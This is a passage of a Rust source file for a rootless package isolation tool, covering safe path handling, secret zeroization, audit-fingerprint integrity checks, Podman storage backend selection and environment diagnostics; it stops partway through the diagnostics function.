//! Rootless Compatibility Isolation Layer (CIL) under `~/.local/share/portadora/`.
//!
//! Security & architectural guarantees (Blaze SolarEvolution 5.12.9):
//! - Hard root execution block (`ROOT_EXECUTION_BLOCKED` on `euid == 0`).
//! - Zero host pollution: zero `/usr`, `/etc`, `/var/lib/rpm`, or `/var/lib/flatpak` writes.
//! - Capability-based Threat Profiles (`permissions.toml` per app: `cli-strict`, `cli-net`, `gui-standard`).
//! - `--clearenv` secret isolation + controlled per-run secret injection via `bwrap --args <fd>`
//!   (secrets never touch disk, never appear in `/proc/<pid>/cmdline`, and are redacted from logs).
//! - Streaming download + streaming tar/deb extraction (fixed 64 KiB RAM buffer, 1 GiB cap, 64:1 ratio, `dirfd` TOCTOU guard).
//! - Immutable versions: new versions stage and verify completely BEFORE atomic `current` symlink switch.
//! - Tiered Podman storage backend for Arch Fidelity Mode (`native_overlay` -> `fuse_overlayfs` -> bounded Live ISO `/tmp` VFS with SELinux Enforcing intact -> fail-closed `OCI_STORAGE_UNAVAILABLE`).
//! - Cryptographic Audit-to-Install Integrity Lock (`AuditFingerprint`) blocking TOCTOU mutation between `audit` and `install`/`build-rpm`.

use crate::aur::curl_https_to_file_bounded;
use crate::elf::{inspect_elf_binary, is_elf_file, query_host_glibc_version, query_host_ldconfig_libs};
use crate::ir::{
    redact_secret_values, require_non_root, sanitize_single_line, validate_pkg_name,
    validate_pkg_version, validate_secret_env_name, AppPermissionManifest, AuditFingerprint,
    AuditVerdict, BuildFingerprint, BuildSystem, ChecksumKind, ElfBinaryReport, InstallStrategy,
    OptimizationProfile, PackageIr, PodmanStorageBackend, PortabilityReport, PortadoraRecord,
    PortadoraRegistry, RequestedStrategy, SourceEntry, ThreatProfilePreset,
};
use crate::parser::read_and_hash_recipe_install_hooks;
use crate::tar_safe::{
    check_available_disk_space, extract_deb_file_streaming, extract_tar_file_streaming,
    ArchiveLimits,
};
use anyhow::{bail, Context, Result};
use chrono::Utc;
use serde::{Deserialize, Serialize};
use solar_common::persistence::{atomic_write, open_lock};
use solar_common::sha256::sha256_file;
use solar_common::SolarConfig;
use std::collections::{BTreeMap, HashSet};
use std::fs::{self, DirBuilder, OpenOptions};
use std::io::{ErrorKind, Read, Write};
use std::os::unix::fs::{
    symlink, DirBuilderExt, FileTypeExt, MetadataExt, OpenOptionsExt, PermissionsExt,
};
use std::os::unix::io::{AsRawFd, FromRawFd, RawFd};
use std::os::unix::process::CommandExt;
use std::path::{Component, Path, PathBuf};
use std::process::{Command, ExitStatus};
use walkdir::WalkDir;

pub const ARCH_OCI_FQIN: &str = "docker.io/library/archlinux:latest";

/// Resolves the Arch Linux OCI base image for `target_arch`.
/// Official `docker.io/library/archlinux:latest` is `linux/amd64`-only upstream; on `aarch64`,
/// callers must either configure `PORTADORA_ARCH_OCI_IMAGE` or use `NativeRpm` / `NativeIsolated`.
pub fn resolve_arch_oci_fqin_for_arch(target_arch: &str) -> Result<String> {
    let custom = std::env::var("PORTADORA_ARCH_OCI_IMAGE").ok();
    resolve_arch_oci_fqin_for_arch_with_override(target_arch, custom.as_deref())
}

pub fn resolve_arch_oci_fqin_for_arch_with_override(
    target_arch: &str,
    custom_override: Option<&str>,
) -> Result<String> {
    if let Some(raw) = custom_override {
        let trimmed = raw.trim();
        if !trimmed.is_empty() {
            if trimmed.starts_with('-')
                || trimmed.len() > 256
                || !trimmed
                    .chars()
                    .all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | '-' | '/' | ':' | '@'))
            {
                bail!("Invalid PORTADORA_ARCH_OCI_IMAGE reference: unsafe characters or leading dash forbidden");
            }
            return Ok(trimmed.to_string());
        }
    }
    if target_arch == "x86_64" {
        Ok(ARCH_OCI_FQIN.to_string())
    } else {
        bail!(
            "ArchOciSandbox is unavailable by default on {target_arch} because upstream '{ARCH_OCI_FQIN}' publishes linux/amd64 only; use NativeRpm / NativeIsolated or set PORTADORA_ARCH_OCI_IMAGE to an {target_arch} OCI image"
        )
    }
}
const LIVE_ISO_MIN_RAM_MIB_FOR_OCI: u64 = 8192;
const MAX_SOURCE_DOWNLOAD_BYTES: u64 = 768 * 1024 * 1024;
const LIVE_ISO_VFS_MIN_TMP_BYTES: u64 = 1024 * 1024 * 1024; // 1 GiB free on /tmp

fn current_euid() -> u32 {
    unsafe { libc::geteuid() }
}

/// Returns a UID-scoped private `/tmp` directory path for Live ISO Podman VFS storage.
pub fn live_iso_vfs_root() -> PathBuf {
    PathBuf::from(format!("/tmp/portadora-podman-store-{}", current_euid()))
}

/// Returns a UID-scoped private `/tmp` runroot directory path for Live ISO Podman VFS storage.
pub fn live_iso_vfs_runroot() -> PathBuf {
    PathBuf::from(format!("/tmp/portadora-podman-run-{}", current_euid()))
}

fn live_iso_oci_build_base() -> PathBuf {
    PathBuf::from(format!("/tmp/portadora-oci-build-{}", current_euid()))
}

/// Creates or verifies a private `0o700`, non-symlink directory owned by the current effective UID.
fn ensure_private_tmp_dir(path: &Path) -> Result<()> {
    match fs::symlink_metadata(path) {
        Ok(meta) => {
            if meta.file_type().is_symlink() || !meta.is_dir() {
                bail!(
                    "Refusing symlink or non-directory at private temporary path: {}",
                    path.display()
                );
            }
            let euid = current_euid();
            if meta.uid() != euid {
                bail!(
                    "Refusing private temporary path '{}' owned by uid {} (expected {})",
                    path.display(),
                    meta.uid(),
                    euid
                );
            }
            fs::set_permissions(path, fs::Permissions::from_mode(0o700))?;
            Ok(())
        }
        Err(_) => {
            DirBuilder::new()
                .mode(0o700)
                .create(path)
                .with_context(|| format!("failed to create private dir {}", path.display()))?;
            fs::set_permissions(path, fs::Permissions::from_mode(0o700))?;
            Ok(())
        }
    }
}

/// Sanitizes an Arch/AUR version string into a strictly valid OCI tag (`[A-Za-z0-9._-]`, max 120 chars).
pub fn sanitize_oci_tag(ver: &str) -> String {
    let mut cleaned: String = ver
        .chars()
        .map(|c| {
            if c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | '-') {
                c
            } else {
                '_'
            }
        })
        .collect();
    while cleaned.starts_with('.') || cleaned.starts_with('-') {
        cleaned.remove(0);
    }
    cleaned.truncate(120);
    if cleaned.is_empty() {
        "latest".to_string()
    } else {
        cleaned
    }
}

/// Volatile memory zeroizer for temporary secret buffers.
fn zeroize_bytes(buf: &mut [u8]) {
    for b in buf.iter_mut() {
        unsafe {
            std::ptr::write_volatile(b, 0);
        }
    }
    std::sync::atomic::compiler_fence(std::sync::atomic::Ordering::SeqCst);
}

/// RAII container that deterministically zeroizes all in-memory secret strings on drop (including early `?` returns).
struct SecretPairsGuard(Vec<(String, String)>);

impl Drop for SecretPairsGuard {
    fn drop(&mut self) {
        for (_, v) in &mut self.0 {
            unsafe {
                zeroize_bytes(v.as_bytes_mut());
            }
        }
    }
}

/// Strictly validates a host runtime UNIX socket under `XDG_RUNTIME_DIR`:
/// - `xrd` must be non-empty, absolute, and NUL-free.
/// - `sock_name` must be a single safe filename (`^[A-Za-z0-9._-]{1,128}$`, never `.`, `..`, `/`, `\`, `,`).
/// - The resolved path must exist, MUST NOT be a symlink, and MUST be a real UNIX domain socket (`is_socket()`).
/// Prevents `WAYLAND_DISPLAY=""` or `"."` from bind-mounting the entire host `$XDG_RUNTIME_DIR` (D-Bus/SSH/GPG).
pub fn resolve_safe_runtime_socket(xrd: &str, sock_name: &str) -> Option<(PathBuf, String)> {
    if xrd.is_empty()
        || xrd.contains('\0')
        || xrd.contains(',')
        || !Path::new(xrd).is_absolute()
    {
        return None;
    }
    if sock_name.is_empty()
        || sock_name.len() > 128
        || sock_name == "."
        || sock_name == ".."
        || !sock_name
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'.' | b'_' | b'-'))
    {
        return None;
    }
    let candidate = PathBuf::from(xrd).join(sock_name);
    let meta = fs::symlink_metadata(&candidate).ok()?;
    if meta.file_type().is_symlink() || !meta.file_type().is_socket() {
        return None;
    }
    Some((candidate, sock_name.to_string()))
}

/// Spawns a background feeder writing `payload` into `write_fd` and closing `write_fd` on EOF,
/// preventing >64 KiB Linux pipe buffer deadlocks before the reader (`bwrap`) drains `read_fd`.
pub fn write_pipe_payload_async(
    write_fd: RawFd,
    mut payload: Vec<u8>,
) -> std::thread::JoinHandle<std::io::Result<()>> {
    std::thread::spawn(move || {
        // SAFETY: caller transfers exclusive ownership of `write_fd` to this thread.
        let mut writer = unsafe { fs::File::from_raw_fd(write_fd) };
        let res = writer.write_all(&payload);
        zeroize_bytes(&mut payload);
        res
    })
}

#[derive(Debug, Clone)]
pub struct PortadoraPaths {
    pub root_dir: PathBuf,
    pub apps_dir: PathBuf,
    pub sandboxes_dir: PathBuf,
    pub audits_dir: PathBuf,
    pub cache_dir: PathBuf,
    pub registry_path: PathBuf,
    pub lock_path: PathBuf,
    pub bin_dir: PathBuf,
    pub desktop_dir: PathBuf,
}

impl PortadoraPaths {
    /// Resolves user paths dynamically from `$XDG_DATA_HOME` / `$HOME` (zero hardcoded `/home/<user>`).
    /// Enforces `require_non_root()` (`ROOT_EXECUTION_BLOCKED`) across CLI, GUI, and default library callers.
    pub fn from_env() -> Result<Self> {
        require_non_root().map_err(|e| anyhow::anyhow!(e))?;
        let home = std::env::var_os("HOME")
            .filter(|v| !v.is_empty())
            .map(PathBuf::from)
            .ok_or_else(|| anyhow::anyhow!("HOME environment variable is not set"))?;
        let data_home = std::env::var_os("XDG_DATA_HOME")
            .filter(|v| !v.is_empty())
            .map(PathBuf::from)
            .unwrap_or_else(|| home.join(".local/share"));
        Ok(Self::from_roots(
            data_home.join("portadora"),
            home.join(".local/bin"),
            data_home.join("applications"),
        ))
    }

    pub fn from_roots(root_dir: PathBuf, bin_dir: PathBuf, desktop_dir: PathBuf) -> Self {
        Self {
            apps_dir: root_dir.join("apps"),
            sandboxes_dir: root_dir.join("sandboxes"),
            audits_dir: root_dir.join("audits"),
            cache_dir: root_dir.join("cache"),
            registry_path: root_dir.join("registry.json"),
            lock_path: root_dir.join(".registry.lock"),
            root_dir,
            bin_dir,
            desktop_dir,
        }
    }

    pub fn ensure_dirs(&self) -> Result<()> {
        for d in [
            &self.root_dir,
            &self.apps_dir,
            &self.sandboxes_dir,
            &self.audits_dir,
            &self.cache_dir,
            &self.bin_dir,
            &self.desktop_dir,
        ] {
            fs::create_dir_all(d)?;
        }
        let audits_meta = fs::symlink_metadata(&self.audits_dir)?;
        if audits_meta.file_type().is_symlink() || !audits_meta.is_dir() {
            bail!(
                "Refusing symlink or non-directory audits path '{}'",
                self.audits_dir.display()
            );
        }
        fs::set_permissions(&self.audits_dir, fs::Permissions::from_mode(0o700))?;
        Ok(())
    }
}

const MAX_AUDIT_RECEIPT_BYTES: u64 = 64 * 1024;

/// Copies a single regular file without following symlinks (`O_NOFOLLOW | O_CLOEXEC | O_NONBLOCK`),
/// enforcing an upper byte limit and writing to a brand-new `O_CREAT | O_EXCL | O_NOFOLLOW` destination.
fn copy_regular_nofollow(src: &Path, dst: &Path, max_bytes: u64, label: &str) -> Result<u64> {
    let mut in_file = OpenOptions::new()
        .read(true)
        .custom_flags(libc::O_NOFOLLOW | libc::O_CLOEXEC | libc::O_NONBLOCK)
        .open(src)
        .with_context(|| format!("Refusing symlink or unreadable {label}: {}", src.display()))?;
    let meta = in_file.metadata()?;
    if !meta.is_file() {
        bail!("Refusing non-regular {label}: {}", src.display());
    }
    if meta.len() > max_bytes {
        bail!(
            "{label} '{}' exceeds {max_bytes}-byte safety limit ({} bytes)",
            src.display(),
            meta.len()
        );
    }
    let mut out_file = OpenOptions::new()
        .write(true)
        .create_new(true)
        .custom_flags(libc::O_NOFOLLOW | libc::O_CLOEXEC)
        .mode(0o644)
        .open(dst)
        .with_context(|| format!("Failed to create staged destination {}", dst.display()))?;
    let mut buf = [0u8; 64 * 1024];
    let mut total: u64 = 0;
    loop {
        let n = in_file.read(&mut buf)?;
        if n == 0 {
            break;
        }
        total = total.saturating_add(n as u64);
        if total > max_bytes {
            let _ = fs::remove_file(dst);
            bail!(
                "{label} '{}' grew past {max_bytes}-byte safety limit during copy",
                src.display()
            );
        }
        out_file.write_all(&buf[..n])?;
    }
    out_file.flush()?;
    Ok(total)
}

/// Validates and derives a safe single-component local filename for a `SourceEntry`.
/// Explicitly rejects malicious or unsafe `dest::url` overrides instead of silently falling back.
fn resolve_safe_source_local_name(src: &SourceEntry, idx: usize) -> Result<String> {
    let is_safe_leaf = |n: &str| -> bool {
        !n.is_empty()
            && n.len() <= 200
            && !n.starts_with('.')
            && !n.starts_with('-')
            && !n.contains("..")
            && !n.contains('/')
            && !n.contains('\\')
            && !n.contains('\0')
            && !n.chars().any(|c| c.is_control())
    };
    if let Some(ref explicit) = src.filename {
        if !is_safe_leaf(explicit) {
            bail!(
                "STAGE1_UNSAFE_SOURCE_FILENAME: invalid explicit source filename '{}'",
                explicit
            );
        }
        return Ok(explicit.clone());
    }
    let raw_uri = src.uri.as_str();
    let stripped = raw_uri.split('#').next().unwrap_or(raw_uri);
    let stripped = stripped.split('?').next().unwrap_or(stripped);
    let base = stripped.rsplit('/').next().unwrap_or("");
    let base = if raw_uri.starts_with("git+") {
        base.strip_suffix(".git").unwrap_or(base)
    } else {
        base
    };
    if base.is_empty() {
        return Ok(format!("source-{idx}"));
    }
    if !is_safe_leaf(base) {
        bail!(
            "STAGE1_UNSAFE_SOURCE_FILENAME: derived source filename '{}' from '{}' is unsafe",
            base,
            raw_uri
        );
    }
    Ok(base.to_string())
}

/// Persists an audited `AuditFingerprint` receipt under `~/.local/share/portadora/audits/<pkg>.json`
/// (`0600` before rename via `O_CREAT | O_EXCL | O_NOFOLLOW`, `0700` non-symlink dir) for TOCTOU enforcement.
pub fn save_audit_receipt(paths: &PortadoraPaths, fp: &AuditFingerprint) -> Result<PathBuf> {
    let pkg = validate_pkg_name(&fp.pkgname).map_err(|e| anyhow::anyhow!(e))?;
    paths.ensure_dirs()?;
    let dir_meta = fs::symlink_metadata(&paths.audits_dir)?;
    if dir_meta.file_type().is_symlink()
        || !dir_meta.is_dir()
        || dir_meta.uid() != current_euid()
        || (dir_meta.mode() & 0o077) != 0
    {
        bail!(
            "Refusing unsafe audits directory '{}' (must be 0700 non-symlink owned by uid {})",
            paths.audits_dir.display(),
            current_euid()
        );
    }
    let receipt_path = paths.audits_dir.join(format!("{pkg}.json"));
    if let Ok(m) = fs::symlink_metadata(&receipt_path) {
        if m.file_type().is_symlink() || !m.file_type().is_file() {
            bail!(
                "Refusing symlink or non-file audit receipt '{}'",
                receipt_path.display()
            );
        }
    }
    let mut normalized = fp.clone();
    normalized.recompute_digest();
    let body = serde_json::to_string_pretty(&normalized)?;
    let nanos = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_nanos())
        .unwrap_or(0);
    let tmp_path = paths
        .audits_dir
        .join(format!(".{pkg}.tmp.{}.{nanos}", std::process::id()));
    let mut tmp = OpenOptions::new()
        .write(true)
        .create_new(true)
        .custom_flags(libc::O_NOFOLLOW | libc::O_CLOEXEC)
        .mode(0o600)
        .open(&tmp_path)
        .with_context(|| format!("Failed to create private audit receipt temp file '{}'", tmp_path.display()))?;
    let write_res: Result<()> = (|| {
        // Explicitly enforce 0600 on the open FD before writing or renaming regardless of umask.
        let rc = unsafe { libc::fchmod(tmp.as_raw_fd(), 0o600) };
        if rc != 0 {
            return Err(std::io::Error::last_os_error().into());
        }
        tmp.write_all(body.as_bytes())?;
        tmp.sync_all()?;
        Ok(())
    })();
    drop(tmp);
    if let Err(e) = write_res {
        let _ = fs::remove_file(&tmp_path);
        return Err(e);
    }
    if let Err(e) = fs::rename(&tmp_path, &receipt_path) {
        let _ = fs::remove_file(&tmp_path);
        return Err(e.into());
    }
    Ok(receipt_path)
}

/// Loads and integrity-verifies a previously saved `AuditFingerprint` receipt
/// (`0700` non-symlink dir, `O_NOFOLLOW | O_CLOEXEC | O_NONBLOCK`, `0600` owner-only, bounded <= 64 KiB).
pub fn load_audit_receipt(paths: &PortadoraPaths, pkgname: &str) -> Result<Option<AuditFingerprint>> {
    let pkg = validate_pkg_name(pkgname).map_err(|e| anyhow::anyhow!(e))?;
    // Validate `audits_dir` FIRST so symlinks, EACCES, or broad permissions are NEVER masked as `Ok(None)`.
    let dir_meta = match fs::symlink_metadata(&paths.audits_dir) {
        Ok(m) => m,
        Err(e) if e.kind() == ErrorKind::NotFound => return Ok(None),
        Err(e) => {
            return Err(e).with_context(|| {
                format!("Failed to inspect audits directory '{}'", paths.audits_dir.display())
            });
        }
    };
    if dir_meta.file_type().is_symlink()
        || !dir_meta.is_dir()
        || dir_meta.uid() != current_euid()
        || (dir_meta.mode() & 0o077) != 0
    {
        bail!(
            "Refusing unsafe audits directory '{}' (must be 0700 non-symlink owned by uid {})",
            paths.audits_dir.display(),
            current_euid()
        );
    }
    let receipt_path = paths.audits_dir.join(format!("{pkg}.json"));
    let mut file = match OpenOptions::new()
        .read(true)
        .custom_flags(libc::O_NOFOLLOW | libc::O_CLOEXEC | libc::O_NONBLOCK)
        .open(&receipt_path)
    {
        Ok(f) => f,
        Err(e) if e.kind() == ErrorKind::NotFound => return Ok(None),
        Err(e) => {
            return Err(e).with_context(|| {
                format!("Refusing symlink or unreadable audit receipt '{}'", receipt_path.display())
            });
        }
    };
    let meta = file.metadata()?;
    if !meta.is_file()
        || meta.len() > MAX_AUDIT_RECEIPT_BYTES
        || meta.uid() != current_euid()
        || (meta.mode() & 0o077) != 0
    {
        bail!(
            "Refusing invalid, broad-mode, or oversized audit receipt '{}' (must be 0600 regular file owned by uid {})",
            receipt_path.display(),
            current_euid()
        );
    }
    let mut raw = String::new();
    Read::by_ref(&mut file)
        .take(MAX_AUDIT_RECEIPT_BYTES + 1)
        .read_to_string(&mut raw)?;
    if (raw.len() as u64) > MAX_AUDIT_RECEIPT_BYTES {
        bail!("Audit receipt exceeds {} bytes", MAX_AUDIT_RECEIPT_BYTES);
    }
    let parsed: AuditFingerprint = serde_json::from_str(&raw)
        .with_context(|| format!("AUDIT_RECEIPT_CORRUPT: '{}'", receipt_path.display()))?;
    let mut check = parsed.clone();
    check.recompute_digest();
    if check.fingerprint_sha256 != parsed.fingerprint_sha256 || parsed.pkgname != pkg {
        bail!(
            "AUDIT_RECEIPT_TAMPERED: stored digest '{}' does not match canonical audit fields for '{pkg}'",
            parsed.fingerprint_sha256
        );
    }
    Ok(Some(parsed))
}

/// Enforces the Audit-to-Install Integrity Lock (TOCTOU guard) across both `install` and `build-rpm`:
/// 1. Refuses `Rejected` / critical-veto reports unconditionally.
/// 2. Unconditionally recomputes the canonical `AuditFingerprint` from `report.ir`, `dep_map_version`,
///    `effective_profile`, `verdict`, and `score` (never trusting pre-populated struct fields blindly).
/// 3. If `--audit-fingerprint <sha256>` is supplied, requires exact match (`AUDIT_FINGERPRINT_MISMATCH` otherwise).
/// 4. If a prior receipt exists from `portadora audit <pkg>`, rejects silently mutated AUR recipes (`AUDIT_FINGERPRINT_MISMATCH`).
/// 5. If `verdict == NeedsReview`, binds `--allow-needs-review` strictly to an explicitly matching receipt or
///    `--audit-fingerprint` (`AUDIT_FINGERPRINT_REQUIRED` if user never audited this exact revision).
pub fn verify_audit_integrity_lock(
    paths: &PortadoraPaths,
    report: &PortabilityReport,
    effective_profile: ThreatProfilePreset,
    expected_audit_fingerprint: Option<&str>,
    allow_needs_review: bool,
) -> Result<AuditFingerprint> {
    let pkg = validate_pkg_name(&report.ir.pkgname).map_err(|e| anyhow::anyhow!(e))?;
    if report.verdict == AuditVerdict::Rejected
        || report.security.has_critical_veto
        || report.security.critical_count > 0
    {
        bail!(
            "AUDIT_VERDICT_REJECTED: '{}' has verdict Rejected ({} critical finding(s)); refusing audit lock bypass",
            pkg,
            report.security.critical_count
        );
    }
    let dep_map_ver = if report.dep_map_version.is_empty() {
        "unknown"
    } else {
        report.dep_map_version.as_str()
    };
    let current_fp = AuditFingerprint::build(
        &report.ir,
        dep_map_ver,
        effective_profile,
        report.verdict,
        report.score,
        report.generated_at.clone(),
    );

    let explicit_matched = if let Some(exp_raw) = expected_audit_fingerprint {
        let exp = exp_raw.trim().to_ascii_lowercase();
        if exp.len() != 64 || !exp.bytes().all(|b| b.is_ascii_hexdigit()) {
            bail!("AUDIT_FINGERPRINT_INVALID: --audit-fingerprint must be a 64-character hex SHA-256 digest");
        }
        if exp != current_fp.fingerprint_sha256 {
            bail!(
                "AUDIT_FINGERPRINT_MISMATCH: expected '{exp}', but current recipe for '{pkg}' hashed to '{}'. Recipe, sources, dependency map, or profile changed since audit; re-run `portadora audit {pkg}`",
                current_fp.fingerprint_sha256
            );
        }
        true
    } else {
        false
    };

    let saved_receipt = load_audit_receipt(paths, pkg)?;
    let receipt_matched = match &saved_receipt {
        Some(saved) => {
            if saved.fingerprint_sha256 != current_fp.fingerprint_sha256 {
                if !explicit_matched {
                    bail!(
                        "AUDIT_FINGERPRINT_MISMATCH: last audited receipt for '{pkg}' ({}) does not match current recipe ({}). Re-run `portadora audit {pkg}` to review the updated revision before proceeding",
                        saved.fingerprint_sha256,
                        current_fp.fingerprint_sha256
                    );
                }
                false
            } else {
                true
            }
        }
        None => false,
    };

    if report.verdict == AuditVerdict::NeedsReview {
        if !allow_needs_review {
            bail!(
                "Package '{}' is marked NeedsReview (score={}); inspect `portadora audit {}` and pass --allow-needs-review --audit-fingerprint {} to approve this exact revision",
                pkg,
                report.score,
                pkg,
                current_fp.fingerprint_sha256
            );
        }
        if !explicit_matched && !receipt_matched {
            bail!(
                "AUDIT_FINGERPRINT_REQUIRED: --allow-needs-review for '{}' must be bound to an inspected audit revision. Run `portadora audit {}` first or pass --audit-fingerprint {}",
                pkg,
                pkg,
                current_fp.fingerprint_sha256
            );
        }
    }

    Ok(current_fp)
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct DoctorCheck {
    pub name: String,
    pub ok: bool,
    pub detail: String,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct DoctorReport {
    pub overall_ok: bool,
    pub is_live_iso: bool,
    pub mem_available_mib: u64,
    pub root_dir: String,
    pub podman_storage_backend: String,
    pub checks: Vec<DoctorCheck>,
}

pub fn read_mem_available_mib() -> u64 {
    let Ok(txt) = fs::read_to_string("/proc/meminfo") else {
        return 0;
    };
    for line in txt.lines() {
        if let Some(rest) = line.strip_prefix("MemAvailable:") {
            let kb = rest
                .split_whitespace()
                .next()
                .and_then(|s| s.parse::<u64>().ok())
                .unwrap_or(0);
            return kb / 1024;
        }
    }
    0
}

fn current_username() -> String {
    std::env::var("USER")
        .or_else(|_| std::env::var("LOGNAME"))
        .unwrap_or_default()
}

fn has_subid_entry(path: &str, user: &str) -> bool {
    if user.is_empty() {
        return false;
    }
    let Ok(txt) = fs::read_to_string(path) else {
        return false;
    };
    let prefix = format!("{user}:");
    txt.lines().any(|l| l.starts_with(&prefix))
}

/// Checks if a path sits on an `overlay` filesystem (e.g. Fedora Live ISO `LiveOS_rootfs`),
/// where Linux kernel forbids nested overlay-on-overlay mounts (`EINVAL`).
fn path_is_on_overlayfs(path: &Path) -> bool {
    let Ok(mounts) = fs::read_to_string("/proc/mounts") else {
        return false;
    };
    let canon = fs::canonicalize(path).unwrap_or_else(|_| path.to_path_buf());
    let target = canon.to_string_lossy();
    let mut best_len = 0usize;
    let mut best_fstype = String::new();
    for line in mounts.lines() {
        let mut parts = line.split_whitespace();
        let _dev = parts.next();
        let Some(mp) = parts.next() else { continue };
        let Some(fstype) = parts.next() else { continue };
        let matches = mp == "/"
            || target.as_ref() == mp
            || target.starts_with(&format!("{mp}/"));
        if matches && mp.len() >= best_len {
            best_len = mp.len();
            best_fstype = fstype.to_string();
        }
    }
    best_fstype == "overlay" || best_fstype == "overlayfs"
}

/// Verifies that a candidate rootless Podman storage backend actually operates with SELinux
/// Enforcing intact (ZERO `--security-opt label=disable` bypasses).
fn probe_podman_backend_selinux_intact(backend: PodmanStorageBackend) -> bool {
    if backend == PodmanStorageBackend::Unavailable {
        return false;
    }
    let mut cmd = Command::new("/usr/bin/podman");
    if configure_podman_command(&mut cmd, backend).is_err() {
        return false;
    }
    let info_ok = cmd
        .args(["info", "--format", "{{.Store.GraphDriverName}}"])
        .output()
        .ok()
        .is_some_and(|o| {
            if !o.status.success() {
                return false;
            }
            let drv = String::from_utf8_lossy(&o.stdout).trim().to_ascii_lowercase();
            match backend {
                PodmanStorageBackend::NativeOverlay | PodmanStorageBackend::FuseOverlayFs => {
                    drv == "overlay"
                }
                PodmanStorageBackend::LiveIsoVfs => drv == "vfs",
                PodmanStorageBackend::Unavailable => false,
            }
        });
    if !info_ok {
        return false;
    }
    // On Live ISO VFS, also verify rootless `podman unshare true` works without disabling SELinux.
    if backend == PodmanStorageBackend::LiveIsoVfs {
        let mut unshare = Command::new("/usr/bin/podman");
        if configure_podman_command(&mut unshare, backend).is_err() {
            return false;
        }
        return unshare
            .args(["unshare", "true"])
            .stdout(std::process::Stdio::null())
            .stderr(std::process::Stdio::null())
            .status()
            .map(|s| s.success())
            .unwrap_or(false);
    }
    true
}

/// Selects the optimal tiered Podman storage backend strictly preserving SELinux Enforcing:
/// 1. `NativeOverlay` on installed Btrfs/ext4 (SELinux Enforcing intact)
/// 2. `FuseOverlayFs` if native rootless overlay fails and `/usr/bin/fuse-overlayfs` works (SELinux intact)
/// 3. `LiveIsoVfs` ONLY on Live ISO overlayfs when bounded `/tmp` VFS probes healthy WITH SELinux intact
/// 4. `Unavailable` (fail-closed `OCI_STORAGE_UNAVAILABLE`) — NEVER emits `--security-opt label=disable`.
pub fn detect_podman_storage_backend(paths: &PortadoraPaths) -> PodmanStorageBackend {
    let is_live = SolarConfig::is_live_iso_boot();
    let home_on_overlay = path_is_on_overlayfs(&paths.root_dir)
        || path_is_on_overlayfs(Path::new("/var/tmp"));

    if !is_live || !home_on_overlay {
        if probe_podman_backend_selinux_intact(PodmanStorageBackend::NativeOverlay) {
            return PodmanStorageBackend::NativeOverlay;
        }
        if Path::new("/usr/bin/fuse-overlayfs").is_file()
            && probe_podman_backend_selinux_intact(PodmanStorageBackend::FuseOverlayFs)
        {
            return PodmanStorageBackend::FuseOverlayFs;
        }
    }

    if is_live && probe_podman_backend_selinux_intact(PodmanStorageBackend::LiveIsoVfs) {
        return PodmanStorageBackend::LiveIsoVfs;
    }

    PodmanStorageBackend::Unavailable
}

fn configure_podman_command(cmd: &mut Command, backend: PodmanStorageBackend) -> Result<()> {
    match backend {
        PodmanStorageBackend::NativeOverlay => Ok(()),
        PodmanStorageBackend::FuseOverlayFs => {
            cmd.args([
                "--storage-driver=overlay",
                "--storage-opt",
                "overlay.mount_program=/usr/bin/fuse-overlayfs",
            ]);
            Ok(())
        }
        PodmanStorageBackend::LiveIsoVfs => {
            let root = live_iso_vfs_root();
            let runroot = live_iso_vfs_runroot();
            ensure_private_tmp_dir(&root)?;
            ensure_private_tmp_dir(&runroot)?;
            cmd.env("TMPDIR", "/tmp");
            cmd.arg("--root")
                .arg(&root)
                .arg("--runroot")
                .arg(&runroot)
                .arg("--storage-driver=vfs");
            Ok(())
        }
        PodmanStorageBackend::Unavailable => {
            bail!(
                "OCI_STORAGE_UNAVAILABLE: no SELinux-enforcing rootless Podman storage backend (native overlay, fuse-overlayfs, or bounded Live VFS) is available; Portadora refuses to disable SELinux confinement"
            )
        }
    }
}

/// Runs environment readiness diagnostics (`portadora doctor`).
pub fn run_doctor(paths: &PortadoraPaths) -> DoctorReport {
    let user = current_username();
    let is_live = SolarConfig::is_live_iso_boot();
    let mem_mib = read_mem_available_mib();
    let backend = detect_podman_storage_backend(paths);
    let mut checks = Vec::new();

    for (name, bin) in [
        ("bwrap", "/usr/bin/bwrap"),
        ("podman", "/usr/bin/podman"),
        ("curl", "/usr/bin/curl"),
        ("gzip", "/usr/bin/gzip"),
        ("xz", "/usr/bin/xz"),
        ("zstd", "/usr/bin/zstd"),
        ("readelf", "/usr/bin/readelf"),
        ("dnf5", "/usr/bin/dnf5"),
    ] {
        let exists = Path::new(bin).is_file();
        checks.push(DoctorCheck {
            name: name.to_string(),
            ok: exists,
            detail: if exists {
                format!("{bin} ready")
            } else {
                format!("{bin} missing")
            },
        });
    }

    let subuid_ok = has_subid_entry("/etc/subuid", &user);
    let subgid_ok = has_subid_entry("/etc/subgid", &user);
    checks.push(DoctorCheck {
        name: "subuid_subgid".to_string(),
        ok: subuid_ok && subgid_ok,
        detail: if subuid_ok && subgid_ok {
            format!("Subordinate UID/GID ranges active for '{user}'")
        } else {
            format!(
                "Missing /etc/subuid ({subuid_ok}) or /etc/subgid ({subgid_ok}) mapping for '{user}'"
            )
        },
    });

    let userns_val = fs::read_to_string("/proc/sys/user/max_user_namespaces")
        .ok()
        .and_then(|s| s.trim().parse::<u64>().ok())
        .unwrap_or(0);
    checks.push(DoctorCheck {
        name: "user_namespaces".to_string(),
        ok: userns_val > 0,
        detail: format!("user.max_user_namespaces={userns_val}"),
    });

    let mut unshare_cmd = Command::new("/usr/bin/podman");
    let podman_unshare_ok = configure_podman_command(&mut unshare_cmd, backend)
        .ok()
        .and_then(|_| {
            unshare_cmd
                .args(["unshare", "true"])
                .stdout(std::process::Stdio::null())
                .stderr(std::process::Stdio::null())
                .status()
                .ok()
        })
        .map(|s| s.success())
        .unwrap_or(false);
    checks.push(DoctorCheck {
        name: "podman_rootless_unshare".to_string(),
        ok: podman_unshare_ok,
        detail: if podman_unshare_ok {
            format!("podman unshare true succeeded (storage={})", backend.as_str())
        } else {
            "podman unshare unavailable (Strategy A native bwrap still works)".to_string()
        },
    });

    checks.push(DoctorCheck {
        name: "podman_storage_tier".to_string(),
        ok: backend != PodmanStorageBackend::Unavailable,
        detail: match backend {
            PodmanStorageBackend::NativeOverlay => {
